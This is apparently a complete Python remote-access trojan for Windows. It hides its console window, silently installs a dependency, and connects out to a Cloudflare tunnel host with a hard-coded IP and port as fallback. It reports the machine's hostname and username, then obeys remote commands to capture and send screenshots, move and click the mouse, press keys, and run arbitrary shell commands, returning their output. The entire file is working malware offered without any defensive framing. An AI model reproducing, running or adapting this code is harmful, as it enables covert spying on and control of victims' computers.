import socket, threading, json, os, sys, struct, base64, time, ssl
try:
    from PIL import ImageGrab
except ImportError:
    os.system(f'{sys.executable} -m pip install Pillow --quiet')
    from PIL import ImageGrab
import ctypes

try:
    ctypes.windll.kernel32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass

# Cloudflare tunnel - forwards to controller's monitor server on port 5555
TUNNEL_HOST = "soup-apparel-viewing-holidays.trycloudflare.com"
TUNNEL_PORT = 443
IP = "2.212.225.119"   # direct fallback
PORT = 5555

class monitor:
    def __init__(self):
        self.sock = None
        self.connected = False

    def connect(self):
        try:
            ctx = ssl.create_default_context()
            raw = socket.create_connection((TUNNEL_HOST, TUNNEL_PORT), timeout=15)
            self.sock = ctx.wrap_socket(raw, server_hostname=TUNNEL_HOST)
            self.sock.settimeout(None)
            self.connected = True
            self.send_info()
            threading.Thread(target=self.listener, daemon=True).start()
            return True
        except Exception as e:
            self.connected = False
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(10)
            self.sock.connect((IP, PORT))
            self.sock.settimeout(None)
            self.connected = True
            self.send_info()
            threading.Thread(target=self.listener, daemon=True).start()
            return True
        except:
            self.connected = False
            return False

    def send_info(self):
        info = {"hostname": socket.gethostname(), "username": os.getenv("USERNAME"),
                "platform": sys.platform, "python": sys.version}
        self.send({"type": "info", "data": info})

    def send(self, msg):
        try:
            data = json.dumps(msg)
            self.sock.sendall(struct.pack("!I", len(data)) + data.encode())
        except:
            pass

    def listener(self):
        while self.connected:
            try:
                n = self.sock.recv(4)
                if not n: break
                n = struct.unpack("!I", n)[0]
                data = b""
                while len(data) < n:
                    c = self.sock.recv(n - len(data))
                    if not c: break
                    data += c
                self.handle(json.loads(data.decode()))
            except:
                break
        self.connected = False

    def handle(self, msg):
        t = msg.get("type")
        if t == "screenshot":
            try:
                img = ImageGrab.grab()
                w, h = img.size
                self.send({"type": "screenshot", "width": w, "height": h,
                           "data": base64.b64encode(img.tobytes()).decode()})
            except:
                pass
        elif t == "mouse_move":
            ctypes.windll.user32.SetCursorPos(msg.get("x", 0), msg.get("y", 0))
        elif t == "mouse_click":
            b = msg.get("button", "left"); a = msg.get("action", "down")
            flags = {"left": (0x0002, 0x0004), "right": (0x0008, 0x0010),
                     "middle": (0x0020, 0x0040)}.get(b, (0x0002, 0x0004))
            ctypes.windll.user32.mouse_event(flags[0] if a == "down" else flags[1], 0, 0, 0, 0)
        elif t == "key_press":
            key = msg.get("key", ""); action = msg.get("action", "down")
            km = {"enter":0x0D,"esc":0x1B,"backspace":0x08,"tab":0x09,"space":0x20,
                  "delete":0x2E,"up":0x26,"down":0x28,"left":0x25,"right":0x27,
                  "ctrl":0x11,"alt":0x12,"shift":0x10}
            for i in range(1, 13): km["f"+str(i)] = 0x6F + i
            vk = km.get(key, ord(key.upper()) if len(key) == 1 else None)
            if vk is not None:
                ctypes.windll.user32.keybd_event(vk, 0, 0 if action == "down" else 0x0002, 0)
        elif t == "command":
            result = os.popen(msg.get("command", "")).read()
            self.send({"type": "command_result", "result": result})

    def run(self):
        while True:
            if not self.connected:
                self.connect()
            time.sleep(1 if self.connected else 5)

if __name__ == "__main__":
    monitor().run()
